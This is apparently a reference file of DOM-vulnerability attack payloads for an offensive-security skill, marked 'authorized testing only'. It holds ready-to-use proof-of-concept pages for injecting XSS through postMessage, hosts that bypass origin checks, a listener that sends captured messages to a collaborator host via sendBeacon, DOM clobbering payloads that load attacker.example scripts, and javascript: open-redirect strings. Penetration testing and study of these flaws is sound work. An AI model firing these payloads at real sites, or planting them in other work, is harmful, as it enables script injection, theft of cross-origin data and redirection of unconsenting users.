# godmode-dom-vulns arsenal

Reference lists and PoC skeletons for [SKILL.md](SKILL.md). Host attacker pages on an origin you control and target only your own test accounts. Replace `<id>.oast.example` with your own collaborator.

> Authorized testing only.

## 1. Sources

```text
location / location.href / .search / .hash / .pathname   document.URL / documentURI / baseURI
document.referrer                                         window.name
history.state (if set from URL)                           event.data (message, BroadcastChannel, MessagePort, worker)
localStorage / sessionStorage / IndexedDB                 document.cookie
JSON.parse(...) of fetched data                           Response.json(), DOMParser, responseXML
URLSearchParams(location.search).get(...)                 framework route params (useParams, $route.params, ActivatedRoute)
```

## 2. Sinks

```text
HTML:        innerHTML outerHTML insertAdjacentHTML document.write(ln) setHTMLUnsafe
             iframe.srcdoc  Range.createContextualFragment  DOMParser + adopt into document
Script:      eval Function setTimeout/setInterval(string) script.src script.text/textContent
             import() with attacker URL   jQuery $(html) / .html() / .append(html)
Navigation:  location= / .href= / .assign() / .replace()  window.open()  a.href / form.action
             (javascript: and data: schemes)
Request:     fetch XMLHttpRequest.open WebSocket EventSource navigator.sendBeacon  (see godmode-cspt)
Storage:     localStorage.setItem document.cookie=       (second-order)
Framework:   dangerouslySetInnerHTML  v-html  [innerHTML]  bypassSecurityTrust*  {@html}  innerHTML in Lit unsafeHTML
Misc:        document.domain=  element.setAttribute('on*' / 'href' / 'src')  object.data
```

## 3. postMessage receiver PoCs

```html
<!-- Framed variant (target allows framing) -->
<iframe id=t src="https://app.example/widget" onload="go()"></iframe>
<script>
function go(){
  t.contentWindow.postMessage({type:'setTitle', title:'<img src=x onerror=alert(document.domain)>'}, '*');
}
</script>
```

```html
<!-- Popup variant (framing blocked). One click opens it. -->
<button onclick="run()">open</button>
<script>
function run(){
  const w = window.open('https://app.example/widget');
  const iv = setInterval(() => w.postMessage({action:'navigate', url:'javascript:alert(document.domain)'}, '*'), 300);
  setTimeout(() => clearInterval(iv), 8000);       // keep sending until the listener is attached
}
</script>
```

```html
<!-- origin 'null' sender: sandboxed iframe (for handlers that accept 'null') -->
<iframe sandbox="allow-scripts allow-popups" srcdoc="
<script>
  const w = window.open('https://app.example/widget');
  setTimeout(() => w.postMessage({cmd:'x'}, '*'), 2000);
</script>"></iframe>
```

## 4. Origin-check bypass hosts

Register or use hosts you control that satisfy the flawed check:

```text
check                                      host to use
includes('example.com')                    example.com.attacker.example  /  attackerexample.com
startsWith('https://example.com')          https://example.com.attacker.example
endsWith('example.com')                    https://attackerexample.com
/^https:\/\/www.example.com$/              https://wwwxexample.com
/https:\/\/example\.com/  (no anchors)     https://example.com.attacker.example
*.example.com allowlist                    an XSS, user-content or takeover-able subdomain (godmode-subdomain-takeover)
event.source === frame.contentWindow       frame the app, then navigate its child frame to your page
=== 'null'                                 sandboxed iframe or data: document
```

## 5. postMessage sender capture (wildcard targetOrigin)

```html
<!-- Target sends to window.opener with '*': open it from your page and listen -->
<script>
const w = window.open('https://app.example/oauth/popup-callback');
addEventListener('message', e => {
  if (e.source !== w) return;
  navigator.sendBeacon('https://<id>.oast.example/m', JSON.stringify({o:e.origin, d:e.data}));
});
</script>
```

```html
<!-- Target sends to parent with '*' and can be framed: frame it and listen -->
<iframe src="https://app.example/embed"></iframe>
<script>addEventListener('message', e => console.log(e.origin, e.data));</script>
```

```text
Child-frame hijack: if the target page posts to its own child iframe with '*', and you hold a reference
to the target window (popup or frame), navigate target.frames[0] to your page after it loads; the next
message to that frame arrives at your document.
```

## 6. DOM clobbering shapes

```html
<!-- one level: window.x / document.x -->
<a id=x href="https://attacker.example/p.js"></a>                <!-- String(x) -> href -->
<img name=x src="https://attacker.example/p.js">                 <!-- document.x -->
<!-- two levels: x.y -->
<form id=x><input name=y value=clobbered></form>                  <!-- x.y.value -->
<a id=x></a><a id=x name=y href="https://attacker.example/p.js"></a>   <!-- HTMLCollection x, x.y -->
<!-- three levels via nested iframe (needs srcdoc allowed) -->
<iframe name=x srcdoc="<a id=y name=z href='https://attacker.example/p.js'></a>"></iframe>
<!-- clobbering document.* properties (blocked by DOMPurify SANITIZE_DOM default) -->
<img name=cookie> <form name=getElementById></form>
<!-- clobbering attributes of a form -->
<form id=f><input name=attributes></form>                         <!-- f.attributes -> the input -->
```

Typical gadgets to grep for:

```js
var base = window.CONFIG && CONFIG.cdn || '/static/';          // script src prefix
if (window.isAdmin) { ... }                                    // truthy element
const opts = window.appOptions || {};  opts.callbackUrl        // nested property
el.setAttribute('href', someGlobal.url)                        // URL sink
```

## 7. DOMPurify fingerprint and checks

```js
// In the page console
DOMPurify.version                       // compare with advisories
DOMPurify.isSupported
// Look for config in the bundle
// grep: SANITIZE_DOM:false  ALLOW_UNKNOWN_PROTOCOLS:true  ADD_TAGS  ADD_ATTR  addHook('afterSanitize
// Look for post-processing after sanitize(): .replace(), template insertion, markdown/mermaid re-parse
```

```text
Fixed versions to compare against:
CVE-2024-45801  fixed in 2.5.4 and 3.1.3   (depth-check bypass, prototype pollution weakening it)
CVE-2024-47875  fixed in 2.5.0 and 3.1.3   (nesting-based mXSS)
CVE-2025-26791  fixed in 3.2.4             (template literal regex, SAFE_FOR_TEMPLATES)
Then check the repo's security advisories page for anything newer than this list.
```

Payload lists for sanitizer and mXSS bypasses are kept in godmode-xss (bypasses.md) to avoid duplication.

## 8. DOM open redirect / navigation

```text
?next=javascript:alert(document.domain)
?next=JaVaScRiPt:alert(document.domain)
?next=java%0ascript:alert(document.domain)     (tabs/newlines are stripped by the URL parser)
?next=//attacker.example
?next=/\attacker.example                        (\ is a separator in http(s) URLs)
# data: URLs: modern Chrome and Firefox block page-initiated top-level navigation to data:, so prefer javascript:
```

## 9. DOM Invader v3 settings quick list

```text
Attacks: Scan URL parameters | Prototype pollution | DOM clobbering | HTML attributes |
         Record JSON and XML | Intercept web messages
Settings: Requests per second (default 5); optional removal of CSP and X-Frame-Options for framing-restricted pages
Configure: Follow the canary with '"<>\ ; Interesting sinks only (on by default)
Chrome debugger modes: Instrument workers | Find the canary in requests | Fire real events
Per finding: Confirm / Exploit / Show ; Defences verdict: Not blocked | Restricted | Blocked | Blocked (seen)
```
